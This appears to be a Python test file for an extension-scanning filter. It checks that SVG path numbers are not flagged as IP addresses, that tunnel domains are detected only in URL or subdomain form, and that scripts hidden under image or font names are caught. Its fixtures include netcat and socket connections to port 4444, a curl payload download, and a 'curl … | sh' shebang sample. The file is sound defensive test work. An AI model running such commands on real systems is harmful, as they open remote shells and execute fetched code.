"""Ruleset 10: what the independent set found, and proof the attack shapes are still caught.

The three shapes below came from the held-out extension set (see docs/ruleset-10-changes.md). Synthetic text only.
"""

from __future__ import annotations

import pytest

from gulyabani.filter.archive_shape import disguised_type
from gulyabani.filter.static_rules import ip_hits, tunnel_hits

# --- numbers in a run (SVG path data) are not addresses ----------------------------------------------------------------

SVG_PATHS = [
    'd="M4.95.75.75 0 001.06-1.061 5.48 5.48 0 01-1.61-3.89"',
    "M2.244.12.12 0 00-.022.068c0 .021.006.045.022.068.412.621",
    'path d="a2.218.75.75 0 101.163.946 18.253 18.253 0 001.67-2.42"',
    "1 2 3 4.5.6.7 8 9 10",
]


@pytest.mark.parametrize("text", SVG_PATHS)
def test_an_address_shape_inside_a_run_of_numbers_is_not_an_address(text: str) -> None:
    assert ip_hits(text) == []


@pytest.mark.parametrize(
    "text",
    [
        'connect("203.0.113.9", 4444)',
        "nc 203.0.113.9 4444",
        "curl http://198.51.100.7/payload",
        'const host = "203.0.113.9";',
        "ssh root@203.0.113.9 -p 22",
        "sock.connect(('198.51.100.7', 8080))",
    ],
)
def test_a_real_looking_destination_is_still_an_address(text: str) -> None:
    assert len(ip_hits(text)) == 1


# --- a bare tunnel domain in a list is data -----------------------------------------------------------------------------

PATTERNS = ["ngrok", "serveo", "pipedream"]


@pytest.mark.parametrize("text", ['"ngrok.io","nh-serv.co.uk"', "list = ['serveo.net', 'x.com']", "ngrok.io"])
def test_a_bare_tunnel_domain_without_a_subdomain_or_a_url_is_not_a_tunnel_use(text: str) -> None:
    assert tunnel_hits(text, PATTERNS) == []


@pytest.mark.parametrize(
    "text",
    [
        'fetch("https://abc123.ngrok.io/p")',
        'x = "wss://relay.serveo.net"',
        'u = "https://ngrok.io/x"',
        "send user@serveo.net",
        'h = "evil.pipedream.net"',
    ],
)
def test_a_tunnel_with_a_subdomain_or_a_url_is_still_found(text: str) -> None:
    assert len(tunnel_hits(text, PATTERNS)) == 1


# --- a `#!` data file with its own extension is not a disguise ------------------------------------------------------------

SHEBANG = b"#!/usr/bin/env cspell-trie reader\nTrieXv3\n"


@pytest.mark.parametrize("path", ["extension/dict/java.trie", "extension/data/words.dict", "extension/data/blob.dat", "extension/x.bin2"])
def test_a_shebang_in_a_file_with_an_unclaiming_extension_is_not_disguised(path: str) -> None:
    assert disguised_type(path, SHEBANG) is None


@pytest.mark.parametrize("path", ["extension/media/logo.png", "extension/media/icon.jpg", "extension/fonts/a.woff2", "extension/notes.txt", "extension/data.json", "extension/readme.md"])
def test_a_script_hiding_under_an_image_font_or_text_name_is_still_disguised(path: str) -> None:
    assert disguised_type(path, b"#!/bin/sh\ncurl http://x.invalid | sh\n") == "script (starts with #!)"


@pytest.mark.parametrize("path", ["extension/run.sh", "extension/bin/launch", "extension/tool.py", "extension/main.js"])
def test_a_script_under_a_script_name_is_not_a_disguise(path: str) -> None:
    assert disguised_type(path, b"#!/bin/sh\necho ok\n") is None


def test_native_programs_and_zip_files_are_unchanged() -> None:
    elf = b"\x7fELF" + b"\x00" * 60
    assert disguised_type("extension/media/logo.png", elf) == "Linux program (ELF)"
    assert disguised_type("extension/media/logo.png", b"PK\x03\x04" + b"\x00" * 30) == "ZIP archive"
